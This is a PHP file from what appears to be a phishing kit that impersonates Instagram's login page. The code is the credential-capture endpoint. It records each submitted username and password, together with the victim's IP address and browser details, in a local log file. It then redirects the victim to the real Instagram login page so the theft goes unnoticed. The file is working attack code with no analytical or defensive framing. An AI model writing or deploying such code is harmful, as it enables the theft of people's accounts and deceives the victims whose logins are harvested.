<?php
/**
 * Instagram Phishing — credential capture endpoint
 *
 * Flow:
 *  1. Victim submits the login form on index.html
 *  2. This script logs the credentials to captured_log.txt (JSON lines)
 *  3. Victim is redirected to the REAL Instagram login page so the
 *     experience feels legitimate and they can log in "successfully"
 */

require_once __DIR__ . '/bootstrap.php';
$config = get_config();

$LOG_FILE = __DIR__ . '/captured_log.txt';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = isset($_POST['username']) ? trim((string) $_POST['username']) : '';
    $password = isset($_POST['password']) ? trim((string) $_POST['password']) : '';

    if ($username !== '' && $password !== '') {
        $entry = [
            'time'         => date('Y-m-d H:i:s'),
            'installer_id' => $config['installer_id'],
            'ip'           => $_SERVER['REMOTE_ADDR'] ?? 'unknown',
            'username'     => $username,
            'password'     => $password,
            'user_agent'   => $_SERVER['HTTP_USER_AGENT'] ?? 'unknown',
        ];
        file_put_contents(
            $LOG_FILE,
            json_encode($entry, JSON_UNESCAPED_SLASHES) . PHP_EOL,
            FILE_APPEND | LOCK_EX
        );
    }
}

// Send the victim to the real Instagram login page.
header('Location: https://www.instagram.com/accounts/login/');
exit;
